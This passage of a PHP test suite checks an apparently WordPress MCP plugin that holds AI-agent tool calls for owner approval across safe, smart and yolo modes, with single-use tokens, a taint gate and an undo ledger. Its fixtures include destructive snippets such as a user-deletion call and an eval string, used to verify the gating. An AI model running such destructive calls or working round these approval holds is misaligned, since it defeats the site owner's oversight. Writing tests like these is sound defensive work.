	verdict( 'wp_delete_term_meta', array( 'term_id' => 24, 'key' => 'many', 'value' => 'v' ), 'run', 'U14', 'U14 one value runs' );
	verdict( 'wp_delete_term_meta', array( 'term_id' => 24, 'key' => 'few' ), 'run', 'U14', 'U14 50 rows runs' );
	verdict( 'wp_delete_term_meta', array( 'term_id' => 24 ), 'run', 'U14', 'U14 no key: the handler refuses' );
	$GLOBALS['post_meta'][ 30 ] = array( 'many' => array_fill( 0, 75, 'v' ), 'few' => array( 'a' ) );
	verdict( 'wp_delete_post_meta', array( 'post_id' => 30, 'key' => 'many' ), 'park', 'U15', 'U15 75 rows parks' );
	verdict( 'wp_delete_post_meta', array( 'id' => 30, 'key' => 'many', 'value' => null ), 'park', 'U15', 'U15 null value counts as omitted' );
	verdict( 'wp_delete_post_meta', array( 'post_id' => 30, 'key' => 'many', 'value' => 'v' ), 'run', 'U15', 'U15 exact value runs' );
	verdict( 'wp_delete_post_meta', array( 'post_id' => 30, 'key' => 'few' ), 'run', 'U15', 'U15 one row runs' );

	// Unruled tools.
	foreach ( array( 'wp_update_post', 'wp_create_post', 'wp_switch_theme', 'wp_activate_plugin', 'wp_get_site_settings', 'wp_update_custom_css' ) as $tool ) {
		verdict( $tool, array( 'id' => 1 ), 'run', 'C', $tool . ' runs automatically' );
	}
	verdict( 'wp_create_snapshot', array(), 'run', 'preview', 'create_snapshot default is a preview' );
	verdict( 'wp_save_snippet', array( 'code' => 'eval( 1 );' ), 'run', 'preview', 'save_snippet default is a preview' );

	// Every rule row has a park case and a run (or preview) case.
	foreach ( BT_MCP_Risk::rules() as $tool => $rows ) {
		$rule = $rows[0][0];
		ok( ! empty( $GLOBALS['seen'][ $rule ]['park'] ) || in_array( $rule, array( 'U8', 'U9', 'U13' ), true ), 'rule ' . $rule . ' has a park case' );
		$neg = ! empty( $GLOBALS['seen'][ $rule ]['run'] ) || in_array( $rule, array( 'A1', 'A2', 'A3', 'A4', 'A5', 'I1', 'I2', 'I3' ), true );
		ok( $neg, 'rule ' . $rule . ' has a run case' );
	}
	eq( count( BT_MCP_Risk::rules() ), 31, 'rules table has 31 tool rows' );
	// classify() is pure: no option, table or audit write.
	$o = $GLOBALS['options'];
	$a = count( $GLOBALS['audit_rows'] );
	foreach ( $GLOBALS['cases'] as $c ) {
		BT_MCP_Risk::classify( $c[0], $c[1] );
	}
	eq( $GLOBALS['options'], $o, 'classify wrote no option' );
	eq( count( $GLOBALS['audit_rows'] ), $a, 'classify wrote no audit row' );
	eq( $GLOBALS['tables'], array(), 'classify wrote no table row' );
}

/* ================================================================== */
/* 3. modes x rules                                                    */
/* ================================================================== */

function test_modes() {
	$cases = $GLOBALS['cases'];
	ok( count( $cases ) > 150, 'mode matrix has ' . count( $cases ) . ' rule cases' );
	foreach ( array( 'safe', 'smart', 'yolo' ) as $mode ) {
		$wrong = array();
		foreach ( $cases as $c ) {
			list( $tool, $args, $want, $rule, $label ) = $c;
			// Rebuild the fixture state the case was recorded under.
			$saved = $GLOBALS['options'];
			set_mode( $mode );
			$v    = BT_MCP_Risk::classify( $tool, $args );
			$park = BT_MCP_Capabilities::parks( $tool, $args, $v );
			$GLOBALS['options'] = $saved;
			if ( 'preview' === $v['rule'] ) {
				$expect = false;
			} elseif ( BT_MCP_Risk::requires_interaction( $tool, $args ) ) {
				// Requires-interaction tools park in every mode, YOLO
				// included. A classifier park keeps its own rule; a run
				// verdict parks under the RI flag.
				$expect = 'park' === $v['verdict'] ? $v['rule'] : 'RI';
			} elseif ( 'yolo' === $mode ) {
				// Only a stop-list hold (hard verdict) parks in YOLO.
				$expect = ( 'park' === $v['verdict'] && ! empty( $v['hard'] ) ) ? $v['rule'] : false;
			} elseif ( 'park' === $v['verdict'] ) {
				$expect = $v['rule'];
			} elseif ( 'safe' === $mode && BT_MCP_Capabilities::is_dangerous( $tool ) ) {
				$expect = 'S0';
			} else {
				$expect = false;
			}
			$got = false === $park ? false : $park['rule'];
			if ( $got !== $expect ) {
				$wrong[] = $mode . ' ' . $label . ' got ' . var_export( $got, true ) . ' want ' . var_export( $expect, true );
			}
			eq( $got, $expect, $mode . ' x ' . $label );
		}
		eq( $wrong, array(), $mode . ': every case matches the mode policy' );
	}
	// Spot checks.
	smart_reset();
	set_mode( 'safe' );
	eq( BT_MCP_Capabilities::parks( 'wp_update_user', array( 'id' => 2, 'first_name' => 'x' ) )['rule'], 'S0', 'safe parks a dangerous tool on the S0 flag' );
	ok( false === BT_MCP_Capabilities::parks( 'wp_update_post', array( 'id' => 2 ) ), 'safe runs a non-dangerous non-rule call' );
	ok( false === BT_MCP_Capabilities::parks( 'wp_restore_snapshot', array( 'nonce' => 'x' ) ), 'safe never parks a preview' );
	ok( BT_MCP_Capabilities::needs_approval( 'wp_delete_post', array( 'id' => 2, 'force' => true ) ), 'safe parks unflagged force delete (U1)' );
	set_mode( 'smart' );
	ok( false === BT_MCP_Capabilities::parks( 'wp_update_user', array( 'id' => 2, 'first_name' => 'x' ) ), 'smart runs a dangerous tool when no rule parks' );
	set_mode( 'yolo' );
	$p = BT_MCP_Capabilities::parks( 'wp_delete_user', array( 'id' => 3 ) );
	eq( is_array( $p ) ? $p['rule'] : false, 'A1', 'yolo still parks user deletion (A1, requires interaction)' );
	ok( ! BT_MCP_Capabilities::needs_approval( 'wp_restore_snapshot', array( 'nonce' => 'abc', 'dry_run' => false ) ), 'yolo runs an actual restore (A2 is not a stop-list hold)' );
	ok( ! BT_MCP_Capabilities::needs_approval( 'wp_restore_snapshot', array( 'nonce' => 'abc' ) ), 'yolo previews stay free' );
	foreach ( array( 'wp_update_author_social', 'wp_update_litespeed_config', 'wp_update_rankmath_globals' ) as $t ) {
		ok( ! BT_MCP_Capabilities::needs_approval( $t, array( 'dry_run' => false ) ), 'yolo runs ' . $t . ' (A3-A5 are not stop-list holds)' );
	}
	eq( BT_MCP_Capabilities::parks( 'wp_run_cron_event', array( 'hook' => 'woocommerce_order_send_email' ) )['rule'], 'H4', 'yolo parks an email cron hook (H4)' );
	eq( BT_MCP_Capabilities::parks( 'wp_run_cron_event', array( 'hook' => 'woocommerce_scheduled_subscription_payment' ) )['rule'], 'H3', 'yolo parks a money cron hook (H3)' );
	ok( ! BT_MCP_Capabilities::needs_approval( 'wp_run_cron_event', array( 'hook' => 'woocommerce_cleanup_sessions' ) ), 'yolo runs a non-money non-email plugin cron hook' );
	smart_snip( 300, 'wp_delete_user( 2 );' );
	smart_snip( 310, 'add_filter( "the_title", function ( $t ) { return $t; } );' );
	smart_snip( 311, 'body { color: #222; }', 'site-css' );
	eq( BT_MCP_Capabilities::parks( 'wp_activate_snippet', array( 'id' => 300, 'dry_run' => false ) )['rule'], 'B6', 'yolo keeps the B6 rule for a destructive PHP snippet' );
	ok( ! BT_MCP_Capabilities::needs_approval( 'wp_activate_snippet', array( 'id' => 310, 'dry_run' => false ) ), 'yolo runs a clean PHP snippet (L17)' );
	ok( ! BT_MCP_Capabilities::needs_approval( 'wp_activate_snippet', array( 'id' => 311, 'dry_run' => false ) ), 'yolo still runs a clean CSS snippet' );
	ok( ! BT_MCP_Capabilities::needs_approval( 'wp_activate_snippet', array( 'id' => 999, 'dry_run' => false ) ), 'yolo missing snippet: the handler refuses, no park' );

}

/* ================================================================== */
/* 3b. requires interaction                                            */
/* ================================================================== */

/** Requires-interaction tools park in every mode with no bypass. */
function test_requires_interaction() {
	smart_reset();
	ok( BT_MCP_Risk::requires_interaction( 'wp_delete_user', array( 'id' => 3 ) ), 'RI: user deletion' );
	ok( ! BT_MCP_Risk::requires_interaction( 'wp_restore_snapshot', array( 'nonce' => 'abc', 'dry_run' => false ) ), 'RI: restore is no longer requires_interaction' );
	ok( ! BT_MCP_Risk::requires_interaction( 'wp_update_author_social', array( 'user_id' => 1, 'twitter' => '@x', 'dry_run' => false ) ), 'RI: author social is no longer requires_interaction' );
	ok( ! BT_MCP_Risk::requires_interaction( 'wp_update_litespeed_config', array( 'dry_run' => false ) ), 'RI: litespeed is no longer requires_interaction' );
	ok( ! BT_MCP_Risk::requires_interaction( 'wp_update_rankmath_globals', array( 'dry_run' => false ) ), 'RI: rankmath globals is no longer requires_interaction' );
	ok( ! BT_MCP_Risk::requires_interaction( 'wp_run_cron_event', array( 'hook' => 'wp_version_check' ) ), 'RI: unflagged tools stay unflagged' );
	ok( ! BT_MCP_Risk::requires_interaction( 'wp_activate_snippet', array( 'id' => 999, 'dry_run' => false ) ), 'RI: snippets are no longer requires_interaction' );
	$c = bt_mcp_get_tool_catalog();
	ok( ! empty( $c['wp_delete_user']['requires_interaction'] ), 'catalog flags wp_delete_user' );
	ok( empty( $c['wp_activate_snippet']['requires_interaction'] ), 'catalog no longer flags wp_activate_snippet' );
	foreach ( array( 'wp_restore_snapshot', 'wp_update_author_social', 'wp_update_litespeed_config', 'wp_update_rankmath_globals' ) as $t ) {
		ok( empty( $c[ $t ]['requires_interaction'] ), 'catalog no longer flags ' . $t );
	}

	// Snippet activation by mode: Safe asks every time (S0), Smart asks for
	// owner approval on clean PHP too, and a snippet the scan stops parks
	// under B6 in every mode.
	smart_reset();
	smart_snip( 400, 'add_filter( "the_title", function ( $t ) { return $t; } );' );
	smart_snip( 300, 'wp_delete_user( 2 );' );
	foreach ( array( 'safe', 'smart', 'yolo' ) as $mode ) {
		smart_reset();
		smart_snip( 400, 'add_filter( "the_title", function ( $t ) { return $t; } );' );
		smart_snip( 300, 'wp_delete_user( 2 );' );
		set_mode( $mode );
		$clean = BT_MCP_Capabilities::parks( 'wp_activate_snippet', array( 'id' => 400, 'dry_run' => false ) );
		eq( false === $clean ? false : $clean['rule'], 'safe' === $mode ? 'S0' : ( 'smart' === $mode ? 'B6' : false ), $mode . ': clean PHP snippet verdict' );
		$r = run( 'wp_activate_snippet', array( 'id' => 300, 'dry_run' => false ) );
		code( $r, 'safe' === $mode ? 'bt_mcp_approval_required' : 'bt_mcp_approval_pending', $mode . ': destructive snippet parks' );
		$d = is_wp_error( $r ) ? $r->get_error_data() : array();
		eq( isset( $d['rule'] ) ? $d['rule'] : null, 'B6', $mode . ': parked under B6' );
		eq( isset( $d['mode'] ) ? $d['mode'] : null, $mode, $mode . ': error carries the mode' );
		ok( ! array_key_exists( 'approval_token', $d ), $mode . ': no token in the payload' );
		eq( $GLOBALS['snips'][300]->active, 0, $mode . ': snippet untouched while parked' );
	}

	// YOLO user deletion: parks, repeat parks again (no do-not-ask-again),
	// one owner token runs it once, then burns.
	smart_reset();
	set_mode( 'yolo' );
	$before = count( pending_rows() );
	$r      = run( 'wp_delete_user', array( 'id' => 3, 'reassign' => 1 ) );
	code( $r, 'bt_mcp_approval_pending', 'yolo: user deletion parks (no bypass)' );
	$d = $r->get_error_data();
	eq( $d['rule'], 'A1', 'yolo: user deletion keeps A1' );
	eq( count( pending_rows() ), $before + 1, 'yolo: one queue row' );
	ok( isset( $GLOBALS['users'][3] ), 'yolo: user untouched while parked' );
	ok( ! array_key_exists( 'approval_token', $d ), 'yolo: no token in the payload' );
	$r2 = run( 'wp_delete_user', array( 'id' => 3, 'reassign' => 1 ) );
	code( $r2, 'bt_mcp_approval_pending', 'yolo: repeat call parks again' );
	$tok = bt_mcp_test_owner_token( $r );
	$ok  = run( 'wp_delete_user', array( 'id' => 3, 'reassign' => 1, 'approval_token' => $tok ) );
	noerr( $ok, 'yolo: owner token runs the parked call' );
	ok( ! isset( $GLOBALS['users'][3] ), 'yolo: user deleted after owner approval' );
	code( run( 'wp_delete_user', array( 'id' => 3, 'reassign' => 1, 'approval_token' => $tok ) ), 'bt_mcp_approval_used', 'yolo: token single use' );

	// YOLO actual restore runs: A2 is a rule park, not a stop-list hold.
	smart_reset();
	set_mode( 'yolo' );
	ok( false === BT_MCP_Capabilities::parks( 'wp_restore_snapshot', array( 'nonce' => 'aaaaaa000001', 'dry_run' => false ) ), 'yolo: an actual restore runs' );
	ok( false === BT_MCP_Capabilities::parks( 'wp_restore_snapshot', array( 'nonce' => 'aaaaaa000001' ) ), 'yolo: restore preview never parks' );
	foreach ( array( 'safe', 'smart' ) as $mode ) {
		set_mode( $mode );
		$p = BT_MCP_Capabilities::parks( 'wp_restore_snapshot', array( 'nonce' => 'aaaaaa000001', 'dry_run' => false ) );
		eq( is_array( $p ) ? $p['rule'] : false, 'A2', $mode . ': restore apply parks under A2' );
	}
}

/* ================================================================== */
/* 3c. stop list in YOLO: the short list that still waits              */
/* ================================================================== */

/** H5 login holds and H3/H4 money and email holds, in every mode. */
function test_stop_list() {
	smart_reset();

	// YOLO: H5 conditions on our own tools still park.
	set_mode( 'yolo' );
	$p = BT_MCP_Capabilities::parks( 'wp_update_user', array( 'id' => 1, 'password' => 'New-pass-123' ) );
	eq( is_array( $p ) ? $p['rule'] : false, 'B1', 'yolo: privileged password change parks B1' );
	$p = BT_MCP_Capabilities::parks( 'wp_update_user', array( 'id' => 1, 'email' => 'new@example.test' ) );
	eq( is_array( $p ) ? $p['rule'] : false, 'B1', 'yolo: privileged email change parks B1' );
	$p = BT_MCP_Capabilities::parks( 'wp_update_user', array( 'id' => 3, 'role' => 'administrator' ) );
	eq( is_array( $p ) ? $p['rule'] : false, 'B1', 'yolo: promoting to a privileged role parks B1' );
	$p = BT_MCP_Capabilities::parks( 'wp_update_user', array( 'id' => 3, 'role' => 'administrator', 'password' => 'New-pass-123' ) );
	eq( is_array( $p ) ? $p['rule'] : false, 'B1', 'yolo: compound promotion with a password change parks B1' );
	$p = BT_MCP_Capabilities::parks( 'wp_update_user', array( 'id' => 3, 'add_roles' => array( 'site_boss' ), 'email' => 'new@example.test' ) );
	eq( is_array( $p ) ? $p['rule'] : false, 'B1', 'yolo: compound promotion with an email change parks B1' );
	$p = BT_MCP_Capabilities::parks( 'wp_update_user', array( 'user_id' => 1, 'password' => 'New-pass-123' ) );
	eq( is_array( $p ) ? $p['rule'] : false, 'B1', 'yolo: user_id alias for a privileged password change parks B1' );
	$p = BT_MCP_Capabilities::parks( 'wp_update_user', array( 'id' => '', 'user_id' => 1, 'password' => 'New-pass-123' ) );
	eq( is_array( $p ) ? $p['rule'] : false, 'B1', 'yolo: empty id falls back to user_id and parks B1' );
	$p = BT_MCP_Capabilities::parks( 'wp_update_user', array( 'id' => '-1fixture', 'password' => 'New-pass-123' ) );
	eq( is_array( $p ) ? $p['rule'] : false, 'B1', 'yolo: malformed id resolving to a privileged user parks B1' );
	$p = BT_MCP_Capabilities::parks( 'wp_update_user', array( 'id' => 1, 'role' => 'editor' ) );
	eq( is_array( $p ) ? $p['rule'] : false, 'B1', 'yolo: demoting a privileged user parks B1' );
	$p = BT_MCP_Capabilities::parks( 'wp_create_user', array( 'username' => 'newadmin', 'email' => 'na@example.test', 'role' => 'administrator' ) );
	eq( is_array( $p ) ? $p['rule'] : false, 'B2', 'yolo: creating a privileged user parks B2' );
	$p = BT_MCP_Capabilities::parks( 'wp_update_site_settings', array( 'admin_email' => 'new@example.test' ) );
	eq( is_array( $p ) ? $p['rule'] : false, 'B3', 'yolo: admin_email change parks B3' );
	// The plain subscriber password change runs in YOLO (B1 is narrowed to privileged).
	ok( false === BT_MCP_Capabilities::parks( 'wp_update_user', array( 'id' => 3, 'password' => 'New-pass-123' ) ), 'yolo: subscriber password change runs' );
	ok( false === BT_MCP_Capabilities::parks( 'wp_create_user', array( 'username' => 'reader', 'email' => 'r@example.test', 'role' => 'subscriber' ) ), 'yolo: creating a subscriber runs' );
	ok( false === BT_MCP_Capabilities::parks( 'wp_update_site_settings', array( 'blogname' => 'X' ) ), 'yolo: blogname change runs' );

	// A user with a direct privileged capability counts even under a plain role.
	$GLOBALS['user_meta'][3]['wp_capabilities'][0]['manage_options'] = true;
	ok( BT_MCP_Risk::user_privileged( 3 ), 'user_privileged reads the user\'s own capabilities' );
	$p = BT_MCP_Capabilities::parks( 'wp_update_user', array( 'id' => 3, 'password' => 'New-pass-123' ) );
	eq( is_array( $p ) ? $p['rule'] : false, 'B1', 'yolo: user with a direct privileged cap parks B1' );
	unset( $GLOBALS['user_meta'][3]['wp_capabilities'][0]['manage_options'] );
	ok( ! BT_MCP_Risk::user_privileged( 3 ), 'subscriber is not privileged' );

	// Multisite super admins count even without a privileged role.
	$GLOBALS['is_multisite'] = true;
	$GLOBALS['super_admins'] = array( 3 => true );
	ok( BT_MCP_Risk::user_privileged( 3 ), 'multisite super admin is privileged' );
	unset( $GLOBALS['super_admins'] );
	$GLOBALS['is_multisite'] = false;
	ok( ! BT_MCP_Risk::user_privileged( 3 ), 'single-site subscriber is not privileged' );

	// Smart still asks about the plain subscriber password change (as before).
	set_mode( 'smart' );
	eq( BT_MCP_Capabilities::parks( 'wp_update_user', array( 'id' => 3, 'password' => 'New-pass-123' ) )['rule'], 'B1', 'smart: subscriber password change still parks B1' );
	ok( BT_MCP_Risk::role_privileged( 'administrator' ), 'administrator role is privileged' );
	ok( BT_MCP_Risk::role_privileged( 'site_boss' ), 'custom role with manage_options is privileged' );
	ok( ! BT_MCP_Risk::role_privileged( 'editor' ), 'editor role is not privileged' );

	// H3/H4 cron holds apply in all three modes.
	foreach ( array( 'safe', 'smart', 'yolo' ) as $mode ) {
		set_mode( $mode );
		eq( BT_MCP_Capabilities::parks( 'wp_run_cron_event', array( 'hook' => 'woocommerce_scheduled_subscription_payment' ) )['rule'], 'H3', $mode . ': money cron hook parks H3' );
		eq( BT_MCP_Capabilities::parks( 'wp_run_cron_event', array( 'hook' => 'woocommerce_order_send_email' ) )['rule'], 'H4', $mode . ': email cron hook parks H4' );
	}
	// YOLO: a plugin cron hook with no money/email word runs; B5 does not hold in YOLO.
	smart_reset();
	set_mode( 'yolo' );
	ok( ! BT_MCP_Capabilities::needs_approval( 'wp_run_cron_event', array( 'hook' => 'woocommerce_cleanup_sessions' ) ), 'yolo: plugin cron hook with no money/email word runs' );
	ok( ! BT_MCP_Capabilities::needs_approval( 'wp_update_user', array( 'id' => 3, 'password' => 'New-pass-123' ) ), 'yolo: subscriber password change needs no approval' );
	ok( BT_MCP_Capabilities::needs_approval( 'wp_update_user', array( 'id' => 1, 'password' => 'New-pass-123' ) ), 'yolo: admin password change needs approval' );
	// get-tool-info reports the same decision the real call gets.
	$info = BT_MCP_Registry::get_tool_info( array( 'name' => 'wp_update_user', 'arguments' => array( 'id' => 1, 'password' => 'x' ) ) );
	ok( ! empty( $info['gating']['would_park'] ) && 'B1' === $info['gating']['rule'], 'get-tool-info: yolo privileged password change reports park B1' );
	$info = BT_MCP_Registry::get_tool_info( array( 'name' => 'wp_update_user', 'arguments' => array( 'id' => 3, 'password' => 'x' ) ) );
	ok( empty( $info['gating']['would_park'] ), 'get-tool-info: yolo subscriber password change reports run' );
	$GLOBALS['caps']['delete_users'] = false;
	$info = BT_MCP_Registry::get_tool_info( array( 'name' => 'wp_delete_user', 'arguments' => array( 'id' => 3, 'reassign' => 1 ) ) );
	ok( empty( $info['gating']['would_park'] ) && 'bt_mcp_forbidden' === $info['gating']['rule'] && empty( $info['gating']['refused'] ) === false, 'get-tool-info: a call the caller cannot run reports refused, not park' );
	$GLOBALS['caps']['delete_users'] = true;
	// Approved rows parked before the stop-list rules still match their new rule.
	ok( BT_MCP_Registry::rule_matches( 'wp_run_cron_event', 'H3', 'B5' ), 'rule_matches: legacy B5 cron row matches H3' );
	ok( BT_MCP_Registry::rule_matches( 'wp_run_cron_event', 'H4', 'B5' ), 'rule_matches: legacy B5 cron row matches H4' );
	ok( BT_MCP_Registry::rule_matches( 'wp_update_rankmath_globals', 'A5', 'RI' ), 'rule_matches: legacy RI row matches A5' );
	ok( BT_MCP_Registry::rule_matches( 'wp_update_author_social', 'A3', 'RI' ), 'rule_matches: legacy RI row matches A3' );
	ok( ! BT_MCP_Registry::rule_matches( 'wp_run_cron_event', 'H3', 'B4' ), 'rule_matches: another stored rule is still refused' );
	ok( ! BT_MCP_Registry::rule_matches( 'wp_update_user', 'B1', 'B2' ), 'rule_matches: a different rule code is still refused' );

	// Step 3: an exact owner approval runs even after a mode change.
	smart_reset();
	set_mode( 'smart' );
	$r = run( 'wp_update_user', array( 'id' => 3, 'password' => 'Token-pass-123' ) );
	code( $r, 'bt_mcp_approval_pending', 'token-after-mode: parked in Smart' );
	$tok = bt_mcp_test_owner_token( $r );
	set_mode( 'yolo' );
	run( 'wp_get_user', array( 'id' => 3 ) );
	code( run( 'wp_update_user', array( 'id' => 3, 'password' => 'Token-pass-123' ) ), 'bt_mcp_approval_pending', 'token-after-mode: without the token a tainted write is held' );
	$ok = run( 'wp_update_user', array( 'id' => 3, 'password' => 'Token-pass-123', 'approval_token' => $tok ) );
	noerr( $ok, 'token-after-mode: the owner token still runs the exact call' );
	eq( $GLOBALS['users'][3]->user_pass, '$P$Bchanged3', 'token-after-mode: password applied' );

	// get-tool-info reports an exact approval as run, and the ack gate as refused.
	smart_reset();
	set_mode( 'smart' );
	$r = run( 'wp_delete_user', array( 'id' => 3, 'reassign' => 1 ) );
	$tok = bt_mcp_test_owner_token( $r );
	$info = BT_MCP_Registry::get_tool_info( array( 'name' => 'wp_delete_user', 'arguments' => array( 'id' => 3, 'reassign' => 1, 'approval_token' => $tok ) ) );
	ok( empty( $info['gating']['would_park'] ), 'get-tool-info: a valid approval token reports run' );
	noerr( run( 'wp_delete_user', array( 'id' => 3, 'reassign' => 1, 'approval_token' => $tok ) ), 'get-tool-info: the token still runs the call afterwards' );
	smart_reset();
	set_mode( 'yolo' );
	run( 'wp_get_user', array( 'id' => 3 ) );
	$info = BT_MCP_Registry::get_tool_info( array( 'name' => 'wp_update_user', 'arguments' => array( 'id' => 3, 'first_name' => 'X' ) ) );
	ok( ! empty( $info['gating']['would_park'] ) && 'T1' === $info['gating']['rule'], 'get-tool-info: taint gate reports parked T1' );
	$info = BT_MCP_Registry::get_tool_info( array( 'name' => 'wp_update_user', 'arguments' => array( 'id' => 3, 'first_name' => 'X', 'untrusted_ack' => true ) ) );
	ok( ! empty( $info['gating']['would_park'] ) && 'T1' === $info['gating']['rule'], 'get-tool-info: untrusted_ack true does not clear the T1 hold' );
	// A call that parks queues before the taint gate, so the lookup reports the hold.
	$info = BT_MCP_Registry::get_tool_info( array( 'name' => 'wp_run_cron_event', 'arguments' => array( 'hook' => 'woocommerce_order_send_email' ) ) );
	ok( ! empty( $info['gating']['would_park'] ) && 'H4' === $info['gating']['rule'], 'get-tool-info: a parked call reports its hold, not the taint gate' );
	smart_reset();
	set_mode( 'smart' );
	$r   = run( 'wp_update_user', array( 'id' => 3, 'password' => 'Stale-pass-123' ) );
	$tok = bt_mcp_test_owner_token( $r );
	$GLOBALS['user_meta'][3]['first_name'] = array( 'Moved' );
	$info = BT_MCP_Registry::get_tool_info( array( 'name' => 'wp_update_user', 'arguments' => array( 'id' => 3, 'password' => 'Stale-pass-123', 'approval_token' => $tok ) ) );
	ok( ! empty( $info['gating']['refused'] ) && 'bt_mcp_approval_stale' === $info['gating']['rule'], 'get-tool-info: a token whose target moved reports stale' );
	smart_reset();
	set_mode( 'safe' );
	$info = BT_MCP_Registry::get_tool_info( array( 'name' => 'wp_update_user', 'arguments' => array( 'id' => 3, 'first_name' => 'X', 'approval_token' => 'deadbeef' ) ) );
	ok( ! empty( $info['gating']['refused'] ) && 'bt_mcp_approval_invalid' === $info['gating']['rule'], 'get-tool-info: an invalid token on a parked call reports refused' );
}

/* ================================================================== */
/* 3d. autonomy retired                                                */
/* ================================================================== */

/** The old full-autonomy option has no effect and its UI is gone. */
function test_autonomy_retired() {
	smart_reset();
	set_mode( 'smart' );
	wp_set_current_user( 1 );
	$GLOBALS['options']['bt_mcp_admin_autonomy'] = '1';
	ok( ! method_exists( 'BT_MCP_Capabilities', 'admin_autonomy' ), 'admin_autonomy() is removed' );
	ok( ! method_exists( 'BT_MCP_Capabilities', 'autonomy_checkin' ), 'autonomy_checkin() is removed' );
	// With the old option still set on the site, the stop list still parks.
	eq( BT_MCP_Capabilities::parks( 'wp_delete_user', array( 'id' => 3 ) )['rule'], 'A1', 'old autonomy option on: user deletion still parks' );
	eq( BT_MCP_Capabilities::parks( 'wp_update_user', array( 'id' => 2, 'password' => 'x' ) )['rule'], 'B1', 'old autonomy option on: password change still parks' );
	$r = run( 'wp_delete_user', array( 'id' => 3, 'reassign' => 1 ) );
	code( $r, 'bt_mcp_approval_pending', 'old autonomy option on: the call parks, no run' );
	ok( isset( $GLOBALS['users'][3] ), 'old autonomy option on: user untouched' );
	eq( BT_MCP_Queue::noted(), array(), 'no check-in rows are written' );
	// The checkbox and notice are gone; the settings screen says YOLO replaces it.
	$admin = isset( $GLOBALS['plugin_sources'] ) ? (string) $GLOBALS['plugin_sources']['includes/admin/class-bt-mcp-admin.php'] : '';
	$screen = isset( $GLOBALS['plugin_sources'] ) && isset( $GLOBALS['plugin_sources']['includes/admin/class-bt-mcp-admin-screen.php'] ) ? (string) $GLOBALS['plugin_sources']['includes/admin/class-bt-mcp-admin-screen.php'] : '';
	$appr  = isset( $GLOBALS['plugin_sources'] ) ? (string) $GLOBALS['plugin_sources']['includes/admin/class-bt-mcp-admin-approvals.php'] : '';
	$inst  = isset( $GLOBALS['plugin_sources'] ) ? (string) $GLOBALS['plugin_sources']['includes/tools/class-bt-mcp-handlers-plugins-install.php'] : '';
	$caps  = isset( $GLOBALS['plugin_sources'] ) ? (string) $GLOBALS['plugin_sources']['includes/class-bt-mcp-capabilities.php'] : '';
	$life  = isset( $GLOBALS['plugin_sources'] ) ? (string) $GLOBALS['plugin_sources']['includes/class-bt-mcp-lifecycle.php'] : '';
	ok( $admin !== '' && false === strpos( $admin, 'name="bt_mcp_admin_autonomy"' ), 'settings screen has no autonomy checkbox' );
	ok( $screen !== '' && false !== strpos( $screen, 'YOLO replaces the old full-autonomy checkbox' ), 'settings screen says YOLO replaces autonomy' );
	ok( $appr !== '' && false === strpos( $appr, 'owner autonomy' ), 'approvals screen has no autonomy notice' );
	ok( $inst !== '' && false === strpos( $inst, 'admin_autonomy' ), 'plugin delete has no autonomy check' );
	ok( $caps !== '' && false === strpos( $caps, 'admin_autonomy' ), 'capabilities has no autonomy flag' );
	ok( $admin !== '' && false === strpos( $admin, 'bt_mcp_admin_autonomy' ), 'settings POST handler no longer reads the old checkbox' );
	ok( $life !== '' && false !== strpos( $life, "'bt_mcp_admin_autonomy'" ), 'option stays in lifecycle OPTIONS for uninstall' );
}

/* ================================================================== */
/* 3b. undo longtext + dry-run ledger                                  */
/* ================================================================== */

function test_undo_longtext() {
	smart_reset();
	$src = $GLOBALS['plugin_sources']['includes/class-bt-mcp-undo.php'];
	ok( false !== strpos( $src, 'state longtext NOT NULL' ), 'undo state column is LONGTEXT' );
	ok( false !== strpos( $src, 'previous longtext NOT NULL' ), 'undo previous column is LONGTEXT' );
	ok( false !== strpos( $src, 'restore_hint longtext NOT NULL' ), 'undo restore_hint column is LONGTEXT' );

	// Round trips at the sizes a real page runs through (A1: sha on read-back).
	foreach ( array( 10240, 65536, 71680, 204800, 614400 ) as $n ) {
		$body = str_repeat( 'a', $n );
		$cap  = array(
			'state' => array( 'post' => array( 'post_content' => $body ) ),
			'hint'  => array( 'tool' => 'wp_update_post', 'args' => array( 'content' => $body ) ),
		);
		$r = BT_MCP_Undo::store( 1, 'wp_update_post', array( 'id' => 2 ), $cap );
		noerr( $r, $n . '-byte snapshot stores' );
		if ( ! is_wp_error( $r ) ) {
			$back = BT_MCP_Undo::row( (int) $r );
			ok( is_array( $back ), $n . '-byte snapshot reads back' );
			if ( is_array( $back ) ) {
				eq( hash( 'sha256', (string) $back['state'] ), BT_MCP_Undo::state_sha( $cap['state'] ), $n . '-byte state sha matches on read-back' );
				eq( hash( 'sha256', (string) $back['restore_hint'] ), hash( 'sha256', wp_json_encode( $cap['hint'] ) ), $n . '-byte hint reads back byte-identical' );
			}
		}
	}

	// A hint over the row cap refuses before the insert, naming both numbers.
	$cap        = array( 'state' => array( 'x' => 1 ), 'hint' => array( 'content' => str_repeat( 'b', BT_MCP_Undo::ROW_MAX_BYTES + 10 ) ) );
	$hint_bytes = strlen( wp_json_encode( $cap['hint'] ) );
	$e          = BT_MCP_Undo::store( 1, 'wp_update_post', array( 'id' => 2 ), $cap );
	code( $e, 'bt_mcp_capture_too_large', 'hint over the row cap is refused' );
	if ( is_wp_error( $e ) ) {
		ok( false !== strpos( $e->get_error_message(), (string) $hint_bytes ), 'refusal names the snapshot bytes' );
		ok( false !== strpos( $e->get_error_message(), (string) BT_MCP_Undo::ROW_MAX_BYTES ), 'refusal names the ledger cap' );
	}

	// A default dry run is a preview, so the registry writes no ledger row.
	foreach ( array( 'wp_delete_block', 'wp_replace_in_post', 'wp_update_block', 'wp_update_post_blocks' ) as $tool ) {
		ok( BT_MCP_Risk::is_preview( $tool, array() ), $tool . ' default dry run is a preview' );
		ok( ! empty( bt_mcp_get_tool_catalog()[ $tool ]['dry_run_default'] ), $tool . ' declares dry_run_default' );
	}
	ok( BT_MCP_Risk::is_preview( 'wp_update_permalink_structure', array( 'dry_run' => true ) ), 'an explicit dry_run true is a preview' );

	set_mode( 'yolo' );
	$before = count( undo_rows() );
	noerr( run( 'wp_update_permalink_structure', array( 'structure' => '/%postname%/', 'dry_run' => true ) ), 'explicit dry run executes' );
	eq( count( undo_rows() ), $before, 'explicit dry run writes zero ledger rows' );
}

function test_capture() {
	smart_reset();
	$catalog  = bt_mcp_get_tool_catalog();
	$reviewed = BT_MCP_Undo::no_capture_reviewed();
	$writes   = 0;
	foreach ( $catalog as $name => $def ) {
		if ( empty( $def['writes'] ) ) {
			ok( empty( $def['capture'] ), $name . ': read tool has no capture' );
			continue;
		}
		++$writes;
		$fn = isset( $def['capture'] ) ? $def['capture'] : '';
